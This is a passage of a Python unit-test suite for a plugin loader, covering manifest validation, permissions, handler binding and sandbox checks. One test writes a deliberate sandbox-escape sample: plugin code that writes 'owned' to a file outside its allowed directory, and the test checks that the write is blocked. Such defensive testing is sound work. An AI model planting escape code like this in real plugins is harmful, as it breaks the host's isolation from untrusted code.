        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_invalid_event(self):
        """非法事件名应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'events': ['invalid']
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_event_dict(self):
        """事件字典声明应通过校验。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('event.subscribe'),
            'events': [{'name': 'plugin:test', 'handler': 'on_test'}]
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_settings_require_permission(self):
        """settings 声明需要 setting.define 权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'settings': [{'key': 'enabled', 'label': 'Enabled'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_permission_items_require_permission(self):
        """permission_items 声明需要 permission.define 权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permission_items': [{'permission': 'view', 'translate': '查看插件'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_permission_presets_require_permission_define(self):
        """验证插件声明角色预设时必须具备 permission.define 能力。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permission_items': [{'permission': 'view', 'translate': '查看插件'}],
            'permission_presets': [{'key': 'viewer', 'title': '观察者', 'permissions': ['view']}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_permission_presets_reject_unknown_permissions(self):
        """验证插件角色预设不能引用未在 permission_items 声明的权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('permission.define'),
            'permission_items': [{'permission': 'view', 'translate': '查看插件'}],
            'permission_presets': [{'key': 'viewer', 'title': '观察者', 'permissions': ['manage']}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_permission_presets_valid(self):
        """验证插件可以声明本插件命名空间内的角色权限预设。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('permission.define'),
            'permission_items': [
                {'permission': 'view', 'translate': '查看插件'},
                {'permission': 'job.submit', 'translate': '提交任务'},
            ],
            'permission_presets': [
                {
                    'key': 'operator',
                    'title': {'zh-CN': '插件操作员', 'en': 'Plugin Operator'},
                    'permissions': ['view'],
                    'permission_prefixes': ['job.'],
                }
            ],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_audit_actions_require_permission(self):
        """audit_actions 声明需要 audit.define 权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'audit_actions': [{'action': '同步数据'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_definition_namespaces(self):
        """定义键必须使用插件命名空间前缀。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('setting.define', 'permission.define', 'audit.define'),
            'settings': [{'key': 'plugin.other.enabled', 'label': 'Enabled'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_plugin_definitions_valid(self):
        """合法的插件定义声明应通过校验。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('setting.define', 'permission.define', 'audit.define'),
            'settings': [{'key': 'enabled', 'label': 'Enabled', 'type': 'bool', 'default': True}],
            'permission_items': [{'permission': 'view', 'translate': '查看测试插件'}],
            'audit_actions': [{'action': '同步数据', 'module': '任务'}],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_dependencies_valid(self):
        """依赖声明（字符串与字典形式）应通过校验。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'dependencies': [
                'plugin_a',
                {'id': 'plugin_b', 'version': '>=1.0.0', 'optional': True},
            ],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_rejects_self_dependency(self):
        """自依赖应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'dependencies': ['test'],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_plugin_apis_require_permission(self):
        """plugin_apis 声明需要 plugin.api 权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'plugin_apis': [{'name': 'get_status', 'handler': 'get_status'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_plugin_hooks_require_permission(self):
        """plugin_hooks 声明需要 plugin.hook 权限。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'plugin_hooks': [{'name': 'before_sync', 'handler': 'before_sync'}],
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_validate_manifest_plugin_apis_and_hooks_valid(self):
        """同时声明 plugin_apis 与 plugin_hooks 应通过校验。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'permissions': perm_decls('plugin.api', 'plugin.hook'),
            'plugin_apis': [{'name': 'get_status', 'handler': 'get_status'}],
            'plugin_hooks': [{'name': 'before_sync', 'handler': 'before_sync'}],
        }
        self._validate_v2_manifest(manifest)

    def test_validate_manifest_empty_node_action(self):
        """空的 node_action 名称应被拒绝。"""
        manifest = {
            'id': 'test', 'name': 'T', 'version': '1',
            'node_actions': [{'name': '', 'handler': 'h'}]
        }
        with self.assertRaises(ValueError):
            self._validate_v2_manifest(manifest)

    def test_register_from_manifest_uses_base_methods_not_plugin_overrides(self):
        """manifest 注册应走基类方法，不触发插件覆写的注册方法。"""
        from src.apps.plugin.base import BasePlugin, PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry

        class OverridePlugin(BasePlugin):
            """覆写各注册方法的测试插件：覆写版本一旦被调用即抛错。"""
            def on_load(self):
                """加载时无需初始化动作。"""
                pass

            def subscribe_event(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

            def register_node_action(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

            def register_frontend_component(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

            def register_config_entry(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

            def register_api_route(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

            def register_plugin_api(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

            def register_plugin_hook(self, *args, **kwargs):
                """不应被 manifest 注册流程调用。"""
                raise AssertionError('override must not be called')

        plugin = OverridePlugin()
        plugin.plugin_id = 'manifest-safe'
        plugin.set_context(PluginContext(
            plugin_id='manifest-safe',
            event_bus=EventBus(),
            registry=PluginRegistry(),
            permissions=['event.subscribe', 'node.action', 'frontend.page', 'frontend.component',
                         'api.route', 'plugin.api', 'plugin.hook'],
            plugin_dir='/tmp/manifest-safe',
        ))
        manifest = {
            'id': 'manifest-safe',
            'name': 'Manifest Safe',
            'version': '1.0.0',
            'permissions': perm_decls('event.subscribe', 'node.action', 'frontend.page', 'frontend.component',
                                      'api.route', 'plugin.api', 'plugin.hook'),
            'events': [{'name': 'node.online', 'handler': 'on_node_online'}],
            'node_actions': [{'name': 'ping', 'handler': 'on_node_ping'}],
            'frontend': [{
                'name': 'Page',
                'type': 'page',
                'entry': 'Page.vue',
                'menu_title': 'Page',
                'menu_section': 'operations',
                'menu_parent': 'sample-operations',
                'menu_title_key': 'navigation.plugin.page',
                'menu_parent_title': '示例管理',
                'menu_parent_title_key': 'navigation.plugin.sampleOperations',
                'menu_parent_icon': 'mdi-rocket-launch',
                'menu_parent_order': 70,
            }],
            'config_entry': {'name': 'Config', 'entry': 'Config.vue'},
            'api_routes': [{'path': 'hello', 'handler': 'api_hello'}],
            'plugin_apis': [{'name': 'get_status', 'handler': 'plugin_get_status'}],
            'plugin_hooks': [{'name': 'before_sync', 'handler': 'plugin_before_sync'}],
        }
        object.__setattr__(plugin.context, 'manifest', manifest)
        plugin.on_node_online = MagicMock()
        plugin.on_node_ping = MagicMock()
        plugin.api_hello = MagicMock()
        plugin.plugin_get_status = MagicMock(return_value={'ok': True})
        plugin.plugin_before_sync = MagicMock(return_value={'accepted': True})
        manifest['events'][0]['handler'] = plugin.on_node_online
        manifest['node_actions'][0]['handler'] = plugin.on_node_ping
        manifest['api_routes'][0]['handler'] = plugin.api_hello
        manifest['plugin_apis'][0]['handler'] = plugin.plugin_get_status
        manifest['plugin_hooks'][0]['handler'] = plugin.plugin_before_sync
        self.create_plugin(
            name='manifest-safe',
            status='enabled',
            permissions=[item['permission'] for item in manifest['permissions']],
        )

        self.loader._register_from_manifest(plugin, manifest)

        self.assertIsNotNone(plugin.context.registry.get_node_action('plugin:manifest-safe:ping'))
        frontend_components = plugin.context.registry.get_all_frontend_components().get('manifest-safe')
        self.assertTrue(frontend_components)
        self.assertEqual(frontend_components[0]['menu_section'], 'operations')
        self.assertEqual(frontend_components[0]['menu_parent'], 'sample-operations')
        self.assertEqual(frontend_components[0]['menu_title_key'], 'navigation.plugin.page')
        self.assertEqual(frontend_components[0]['menu_parent_title'], '示例管理')
        self.assertEqual(frontend_components[0]['menu_parent_title_key'], 'navigation.plugin.sampleOperations')
        self.assertEqual(frontend_components[0]['menu_parent_icon'], 'mdi-rocket-launch')
        self.assertEqual(frontend_components[0]['menu_parent_order'], 70)
        self.assertTrue(plugin.context.registry.get_config_entry('manifest-safe'))
        self.assertTrue(plugin.context.registry.get_all_api_routes().get('manifest-safe'))
        self.assertTrue(plugin.context.registry.get_plugin_api('manifest-safe', 'get_status'))
        self.assertTrue(plugin.context.registry.get_plugin_hook('manifest-safe', 'before_sync'))

    def test_load_plugin_binds_effective_manifest_to_context(self):
        """Hook 合并后的有效 manifest 必须随插件上下文跨重载可用。"""
        from src.apps.plugin.core.sandbox import PluginSandbox
        from src.plugin_sdk.hook_registry import HookDefinitions

        plugin_dir = '/tmp/effective-manifest-plugin'
        manifest = {
            'id': 'effective-manifest-plugin',
            'name': 'Effective Manifest Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('event.subscribe'),
        }
        event_handler = MagicMock()

        class EffectiveManifestPlugin(BasePlugin):
            """声明单个事件订阅的测试插件。"""

            _hook_definitions = HookDefinitions(events=({
                'name': 'runner.exec.artifact_ready',
                'handler': event_handler,
            },))

            def on_load(self) -> None:
                """测试插件无需额外加载逻辑。"""

        with patch.object(self.loader, 'load_manifest', return_value=manifest), \
             patch.object(self.loader, '_find_plugin_class', return_value=EffectiveManifestPlugin), \
             patch.object(self.loader, '_register_manifest_callables'), \
             patch.object(self.loader, '_register_from_manifest'), \
             patch.object(PluginSandbox, 'validate_plugin_code', return_value=[]), \
             patch.object(PluginSandbox, 'execute_safe'):
            plugin = self.loader.load_plugin(plugin_dir)

        context_manifest = getattr(plugin.context, 'manifest', {})
        self.assertEqual(
            [item['name'] for item in context_manifest.get('events') or []],
            ['runner.exec.artifact_ready'],
        )

    def test_load_plugin_binds_declared_object_storage_port(self):
        """加载时应把声明的对象存储 Port 绑定到插件上下文。"""
        from src.apps.plugin.core.port_adapters import StoragePortAdapter
        from src.apps.plugin.core.sandbox import PluginSandbox

        plugin_dir = '/tmp/storage-context-plugin'
        manifest = {
            'api_version': 2,
            'sdk_version': '^3.0',
            'id': 'storage-context-plugin',
            'name': 'Storage Context Plugin',
            'version': '1.0.0',
            'permissions': perm_decls('plugin.storage.read'),
            'storage': {
                'bucket_quota_bytes': 4096,
                'max_object_bytes': 1024,
                'allowed_content_types': ['application/octet-stream'],
                'retention_days': 1,
            },
        }

        class StorageContextPlugin(BasePlugin):
            """声明存储配额的测试插件。"""
            def on_load(self) -> None:
                """测试插件无需额外加载逻辑。"""
                pass

        with patch.object(self.loader, 'load_manifest', return_value=manifest), \
             patch.object(self.loader, '_find_plugin_class', return_value=StorageContextPlugin), \
             patch.object(self.loader, '_register_manifest_callables'), \
             patch.object(self.loader, '_register_from_manifest'), \
             patch.object(PluginSandbox, 'validate_plugin_code', return_value=[]), \
             patch.object(PluginSandbox, 'execute_safe'):
            plugin = self.loader.load_plugin(plugin_dir)

        self.assertIsInstance(plugin.context.storage, StoragePortAdapter)
        self.assertEqual(plugin.context.storage._quota().max_object_bytes, 1024)

    def test_get_loaded_plugin(self):
        """已加载插件可按 id 获取。"""
        self.loader._loaded_plugins['p1'] = {'manifest': {}, 'dir': '/tmp'}
        self.assertIsNotNone(self.loader.get_loaded_plugin('p1'))

    def test_get_loaded_plugin_not_found(self):
        """未加载的插件应返回 None。"""
        self.assertIsNone(self.loader.get_loaded_plugin('nonexistent'))

    def test_get_all_loaded_plugins(self):
        """应返回全部已加载插件。"""
        self.loader._loaded_plugins['p1'] = {'manifest': {}}
        self.loader._loaded_plugins['p2'] = {'manifest': {}}
        result = self.loader.get_all_loaded_plugins()
        self.assertEqual(len(result), 2)

    def test_unload_plugin(self):
        """卸载插件应清理注册项并停止本地与节点服务 Port。"""
        mock_plugin = MagicMock()
        local_service_port = MagicMock()
        node_service_port = MagicMock()
        self.loader._loaded_plugins['p1'] = {
            'instance': mock_plugin, 'manifest': {}, 'dir': '/tmp'
        }
        with patch('src.apps.plugin.core.sandbox.PluginSandbox.execute_safe'), \
             patch('src.apps.plugin.core.event_bus.EventBus.unsubscribe_all'), \
             patch('src.apps.plugin.core.registry.PluginRegistry.unregister_plugin'), \
             patch('src.apps.plugin.core.venv_manager.plugin_venv_manager.remove_from_path'), \
             patch(
                 'src.apps.plugin.core.port_adapters.LocalServicePortAdapter.default',
                 return_value=local_service_port,
             ), \
             patch(
                 'src.apps.plugin.core.port_adapters.NodeServicePortAdapter.default',
                 return_value=node_service_port,
             ):
            self.loader.unload_plugin('p1', sandbox_disabled=True)
        self.assertNotIn('p1', self.loader._loaded_plugins)
        local_service_port.stop_all.assert_called_once_with('p1')
        node_service_port.stop_all_tcp_relays.assert_called_once_with('p1')

    def test_unload_plugin_clears_declared_backend_hooks(self):
        """卸载插件应清除其声明的后端 Hook。"""
        from src.plugin_sdk.hooks import (
            _DECLARED_HOOKS,
            declared_hooks_for_module,
        )

        plugin_id = 'p1'
        module_name = f'plugins.{plugin_id}.backend'
        _DECLARED_HOOKS[f'{module_name}.hooks'].append({
            'type': 'route',
            'path': '/stale',
            'handler': lambda request: request,
            'handler_name': 'stale',
        })
        mock_plugin = MagicMock()
        self.loader._loaded_plugins[plugin_id] = {
            'instance': mock_plugin,
            'manifest': {},
            'dir': '/tmp',
        }
        try:
            with patch('src.apps.plugin.core.sandbox.PluginSandbox.execute_safe'), \
                 patch('src.apps.plugin.core.event_bus.EventBus.unsubscribe_all'), \
                 patch('src.apps.plugin.core.registry.PluginRegistry.unregister_plugin'), \
                 patch('src.apps.plugin.core.venv_manager.plugin_venv_manager.remove_from_path'), \
                 patch('src.apps.plugin.core.port_adapters.LocalServicePortAdapter.default'), \
                 patch('src.apps.plugin.core.port_adapters.NodeServicePortAdapter.default'):
                self.loader.unload_plugin(plugin_id, sandbox_disabled=True)
            self.assertEqual(declared_hooks_for_module(module_name), [])
        finally:
            _DECLARED_HOOKS.pop(f'{module_name}.hooks', None)

    def test_unload_plugin_not_loaded(self):
        """卸载未加载的插件不应报错。"""
        self.loader.unload_plugin('nonexistent')

    def test_owned_runtime_resource_finalizer_unregisters_provider_ports(self):
        """卸载时应注销插件占用的运行时资源（worker、调度、SCM 等）。"""
        scheduler_port = MagicMock()
        with patch(
            'src.apps.workers.task_queue.unregister_handlers_by_owner'
        ) as unregister_workers, patch(
            'src.apps.plugin.core.port_adapters.SchedulerPortAdapter.default',
            return_value=scheduler_port,
        ), patch(
            'src.apps.plugin.ports.scm.default_scm_provider_registry.unregister'
        ) as unregister_scm:
            self.loader._unregister_owned_runtime_resources('p1')

        unregister_workers.assert_called_once_with('p1')
        scheduler_port.unregister_plugin_jobs.assert_called_once_with('p1')
        unregister_scm.assert_called_once_with('p1')

    def test_reload_plugin_not_loaded(self):
        """重载未加载的插件应抛出 ValueError。"""
        with self.assertRaises(ValueError):
            self.loader.reload_plugin('nonexistent')

    def test_resolve_handler_rejects_legacy_attribute_lookup(self):
        """已废弃的属性名查找应返回 None。"""
        mock_plugin = MagicMock()
        mock_plugin.test_handler = MagicMock()
        handler = self.loader._resolve_handler(mock_plugin, 'test_handler')
        self.assertIsNone(handler)

    def test_resolve_handler_rejects_legacy_dotted_lookup(self):
        """已废弃的点号路径查找应返回 None。"""
        mock_plugin = MagicMock()
        mock_plugin.nested = MagicMock()
        mock_plugin.nested.handler = MagicMock()
        handler = self.loader._resolve_handler(mock_plugin, 'nested.handler')
        self.assertIsNone(handler)

    def test_resolve_handler_empty(self):
        """空处理器名应返回 None。"""
        handler = self.loader._resolve_handler(MagicMock(), '')
        self.assertIsNone(handler)

    def test_resolve_handler_not_found(self):
        """处理器不存在时应返回 None。"""
        mock_plugin = MagicMock()
        mock_plugin.plugin_id = 'missing-plugin'
        handler = self.loader._resolve_handler(mock_plugin, 'missing')
        self.assertIsNone(handler)

    def test_resolve_handler_dotted_not_found(self):
        """点号路径处理器不存在时应返回 None。"""
        mock_plugin = MagicMock()
        mock_plugin.plugin_id = 'missing-plugin'
        handler = self.loader._resolve_handler(mock_plugin, 'missing.handler')
        self.assertIsNone(handler)

    def test_bind_plugin_handler_exposes_current_plugin_only_during_call(self):
        """包装后的处理器仅在调用期间暴露当前插件。"""
        from src.plugin_sdk.runtime import get_plugin

        plugin = MagicMock()
        plugin.plugin_id = 'p1'

        def handler():
            """返回当前绑定的插件。"""
            return get_plugin('p1')

        wrapped = self.loader._bind_plugin_handler(plugin, handler)

        self.assertIs(wrapped(), plugin)
        with self.assertRaises(RuntimeError):
            get_plugin()

    def test_bind_plugin_handler_supports_async_handler(self):
        """异步处理器同样应绑定插件上下文。"""
        from src.plugin_sdk.runtime import get_plugin

        plugin = MagicMock()
        plugin.plugin_id = 'p1'

        async def handler():
            """返回当前绑定的插件。"""
            return get_plugin('p1')

        wrapped = self.loader._bind_plugin_handler(plugin, handler)

        self.assertIs(asyncio.run(wrapped()), plugin)
        with self.assertRaises(RuntimeError):
            get_plugin()

    def test_bind_plugin_handler_rebinds_target_sdk_context(self):
        """调用处理器时应重绑到目标插件的 SDK 上下文。"""
        from src.plugin_sdk.runtime import bind_context, get_context

        target_context = object()
        publisher_context = object()

        class HandlerPlugin:
            """携带目标 SDK 上下文的插件桩。"""
            plugin_id = 'target-plugin'
            context = target_context

        plugin = HandlerPlugin()
        wrapped = self.loader._bind_plugin_handler(plugin, get_context)

        with bind_context(publisher_context):
            self.assertIs(wrapped(), target_context)
            self.assertIs(get_context(), publisher_context)

    def test_bind_plugin_handler_rebinds_target_sdk_context_for_async_handler(self):
        """异步处理器同样应重绑到目标插件的 SDK 上下文。"""
        from src.plugin_sdk.runtime import bind_context, get_context

        target_context = object()
        publisher_context = object()

        class HandlerPlugin:
            """携带目标 SDK 上下文的插件桩。"""
            plugin_id = 'target-plugin'
            context = target_context

        async def handler():
            """返回当前 SDK 上下文。"""
            return get_context()

        wrapped = self.loader._bind_plugin_handler(HandlerPlugin(), handler)

        with bind_context(publisher_context):
            self.assertIs(asyncio.run(wrapped()), target_context)
            self.assertIs(get_context(), publisher_context)

    def test_bind_plugin_handler_preserves_matching_runtime_call_context(self):
        """运行时上下文与目标插件一致时应原样保留。"""
        from types import SimpleNamespace
        from src.plugin_sdk.runtime import bind_context, get_context

        target_context = SimpleNamespace(plugin_id='target-plugin')
        runtime_context = SimpleNamespace(
            plugin_id='target-plugin',
            call_context={'caller_plugin_id': 'caller-plugin'},
        )

        class HandlerPlugin:
            """携带目标 SDK 上下文的插件桩。"""
            plugin_id = 'target-plugin'
            context = target_context

        wrapped = self.loader._bind_plugin_handler(HandlerPlugin(), get_context)

        with bind_context(runtime_context):
            self.assertIs(wrapped(), runtime_context)
            self.assertIs(get_context(), runtime_context)

    def test_find_plugin_class_blocks_top_level_file_write(self):
        """模块顶层越权写文件应被拦截。"""
        import tempfile
        import shutil
        from src.apps.plugin.core.loader import PluginModuleLoadError

        tmpdir = tempfile.mkdtemp()
        plugin_dir = os.path.join(tmpdir, 'p1')
        backend_dir = os.path.join(plugin_dir, 'backend')
        outside_path = os.path.join(tmpdir, 'outside.txt')
        os.makedirs(backend_dir)
        with open(os.path.join(backend_dir, '__init__.py'), 'w') as f:
            f.write(
                'from src.plugin_sdk import Plugin\n'
                f'open({outside_path!r}, "w").write("owned")\n'
                'class P(Plugin):\n'
                '    def on_load(self):\n'
                '        pass\n'
            )
        try:
            with self.assertRaises(PluginModuleLoadError) as ctx:
                self.loader._find_plugin_class('p1', backend_dir, False, [])
            self.assertEqual(ctx.exception.plugin_id, 'p1')
            self.assertIn('无权访问文件', ctx.exception.message)
            self.assertFalse(os.path.exists(outside_path))
        finally:
            shutil.rmtree(tmpdir, ignore_errors=True)

    def test_load_plugin_allows_normal_getattr_and_trusted_registration(self):
        """正常 getattr 与可信注册流程应不受沙箱限制影响。"""
        import tempfile
        import shutil
        from src.apps.setting.models import Settings

        tmpdir = tempfile.mkdtemp()
        plugin_dir = os.path.join(tmpdir, 'p_getattr')
        backend_dir = os.path.join(plugin_dir, 'backend')
        os.makedirs(backend_dir)
        with open(os.path.join(plugin_dir, 'plugin.yaml'), 'w') as f:
            f.write(
                'id: p_getattr\n'
                'name: P Getattr\n'
                'version: 1.0.0\n'
                'api_version: 2\n'
                'sdk_version: ^3.0\n'
                'permissions:\n'
                '  - permission: setting.define\n'
                '    purpose: register test settings\n'
                '    effect: settings are created under the plugin namespace\n'
                '  - permission: api.route\n'
                '    purpose: register test api route\n'
                '    effect: the plugin exposes a test route\n'
                'settings:\n'
                '  - key: enabled\n'
                '    label: Enabled\n'
                '    type: bool\n'
                '    default: true\n'
                'api_routes:\n'
                '  - path: hello\n'
                '    handler: api_hello\n'
                '    methods:\n'
                '      - GET\n'
            )
        with open(os.path.join(backend_dir, '__init__.py'), 'w') as f:
            f.write(
                'from src.plugin_sdk import PluginService\n'
                '\n'
                'class PGetattr(PluginService):\n'
                '    plugin_id = "p_getattr"\n'
                '    def api_hello(self, request):\n'
                '        return getattr(request, "method", None)\n'
                '\n'
                'plugin = PGetattr()\n'
                'plugin.event_handlers = {"api_hello": plugin.api_hello}\n'
            )
        try:
            self.create_plugin(
                name='p_getattr',
                status='enabled',
                permissions=['setting.define', 'api.route'],
                approved_permissions=['setting.define', 'api.route'],
            )

            plugin = self.loader.load_plugin(plugin_dir)

            self.assertEqual(plugin.plugin_id, 'p_getattr')
            self.assertTrue(
                PluginSettingDefinition.objects.filter(
                    plugin__name='p_getattr',
                    key='plugin.p_getattr.enabled',
                    active=True,
                ).exists()
            )
            self.assertEqual(Settings.objects.get(key='plugin.p_getattr.enabled').value, 'true')
            from src.apps.plugin.core.sandbox import PluginSandbox
            handler = plugin.resolve_handler('api_hello')
            self.assertIsNotNone(handler)
            result = PluginSandbox().execute_safe(
                'p_getattr',
                handler,
                type('Request', (), {'method': 'GET'})(),
                permissions=plugin.context.permissions,
                plugin_dir=plugin.context.plugin_dir,
            )
            self.assertEqual(result, 'GET')
        finally:
            self.loader.unload_plugin('p_getattr')
            shutil.rmtree(tmpdir, ignore_errors=True)


class PluginContextTests(BaseTestCase):
    """PluginContext 权限判定测试：精确、通配、作用域与文件路径授权。"""
    def setUp(self):
        """构造带常用权限的插件上下文。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.base import PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry
        self.bus = EventBus()
        self.registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='p1', event_bus=self.bus, registry=self.registry,
            permissions=['node.info', 'cache.read', 'file.path:/tmp'],
            plugin_dir='/tmp/p1',
        )

    def tearDown(self):
        """清理单例状态。"""
        super().tearDown()
        _reset_singletons()

    def test_has_permission_exact(self):
        """精确权限命中应返回 True。"""
        self.assertTrue(self.ctx.has_permission('node.info'))

    def test_has_permission_denied(self):
        """未声明的权限应返回 False。"""
        self.assertFalse(self.ctx.has_permission('node.command'))

    def test_has_permission_wildcard(self):
        """node.* 通配权限应匹配所有 node 权限。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['node.*'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_permission('node.info'))
        self.assertTrue(ctx.has_permission('node.command'))

    def test_has_permission_star_all(self):
        """* 通配匹配普通权限，但跨插件 API 仍需精确授权。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['*'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_permission('anything'))
        self.assertFalse(ctx.has_permission('plugin.api:provider-registry.register_provider'))

    def test_has_permission_scoped_plugin_wildcard(self):
        """作用域插件通配只匹配指定插件的 API。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['plugin.api', 'plugin.api:provider-registry.*'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_permission('plugin.api'))
        self.assertTrue(ctx.has_permission('plugin.api:provider-registry.register_provider'))
        self.assertFalse(ctx.has_permission('plugin.api:oauth-provider.register_provider'))

    def test_has_permission_file_path_exact(self):
        """文件路径权限按前缀匹配且不误匹配兄弟路径。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['file.path:/data'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_permission('file.path:/data/sub'))
        self.assertFalse(ctx.has_permission('file.path:/database'))
        self.assertFalse(ctx.has_permission('file.path:/other'))

    def test_has_permission_file_path_wildcard(self):
        """file.path 通配应放行任意路径。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['file.path'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_permission('file.path:/any/path'))

    def test_has_network_access(self):
        """声明 network.access 应允许网络访问。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['network.access'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_network_access())

    def test_has_network_access_sandbox_disabled(self):
        """沙箱关闭时无需声明即允许网络访问。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=[], plugin_dir='/tmp/p2', sandbox_disabled=True,
        )
        self.assertTrue(ctx.has_network_access())

    def test_has_package_install(self):
        """声明 package.install 应允许安装包。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['package.install'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_package_install())

    def test_has_package_manage(self):
        """package.manage 应同时允许安装。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['package.manage'], plugin_dir='/tmp/p2',
        )
        self.assertTrue(ctx.has_package_install())

    def test_get_allowed_file_paths(self):
        """应返回 file.path 授权的路径列表。"""
        paths = self.ctx.get_allowed_file_paths()
        self.assertEqual(paths, ['/tmp'])

    def test_get_allowed_file_paths_empty(self):
        """未授权文件路径时应返回空列表。"""
        ctx = PluginContext(
            plugin_id='p2', event_bus=self.bus, registry=self.registry,
            permissions=['node.info'], plugin_dir='/tmp/p2',
        )
        self.assertEqual(ctx.get_allowed_file_paths(), [])

    def test_get_plugin_data_dir(self):
        """插件数据目录应位于 DATA_DIR/plugin-data/<plugin_id>。"""
        with patch('os.makedirs'):
            data_dir = self.ctx.get_plugin_data_dir()
            from django.conf import settings
            self.assertEqual(data_dir, os.path.join(settings.DATA_DIR, 'plugin-data', self.ctx.plugin_id))


class BasePluginTests(BaseTestCase):
    """BasePlugin 通用能力测试：权限、事件订阅、注册与命令执行委托。"""
    def setUp(self):
        """构造带全量常用权限的插件实例与数据库记录。"""
        super().setUp()
        _reset_singletons()
        from src.apps.plugin.base import BasePlugin, PluginContext
        from src.apps.plugin.core.event_bus import EventBus
        from src.apps.plugin.core.registry import PluginRegistry

        class ConcretePlugin(BasePlugin):
            """最小可实例化插件：仅提供 on_load。"""
            def on_load(self):
                """加载时无需初始化动作。"""
                pass

        self.plugin_class = ConcretePlugin
        bus = EventBus()
        registry = PluginRegistry()
        self.ctx = PluginContext(
            plugin_id='p1', event_bus=bus, registry=registry,
            permissions=['node.info', 'cache.read', 'cache.write',
                         'file.read', 'file.write', 'database.read', 'database.write',
                         'event.subscribe', 'event.publish', 'node.action', 'api.route',
                         'plugin.api', 'plugin.api:target.get_status',
                         'plugin.hook', 'plugin.hook:target-hook.before_sync',
                         'frontend.page', 'frontend.widget', 'frontend.component',
                         'setting.define', 'setting.read', 'setting.write',
                         'command.read',
                         'permission.define', 'audit.define', 'audit.write'],
            plugin_dir='/tmp/p1',
        )
        self.plugin = ConcretePlugin()
        self.plugin.plugin_id = 'p1'
        self.plugin.set_context(self.ctx)
        self.db_plugin = self.create_plugin(name='p1', status='enabled')

    def tearDown(self):
        """清理单例状态。"""
        super().tearDown()
        _reset_singletons()

    def test_set_context(self):
        """set_context 应绑定插件上下文。"""
        self.assertIs(self.plugin.context, self.ctx)

    def test_initialize_setting_if_empty_preserves_the_first_committed_value(self):
        """原子初始化不能让第二个候选覆盖第一个 challenge 的签名密钥。"""
        from src.apps.setting.models import Settings

        PluginSettingDefinition.objects.create(
            plugin=self.db_plugin,
            key='plugin.p1.bootstrap_secret',
            label='Bootstrap secret',
            default_value='',
            data_type='str',
            ui={'component': 'hidden'},
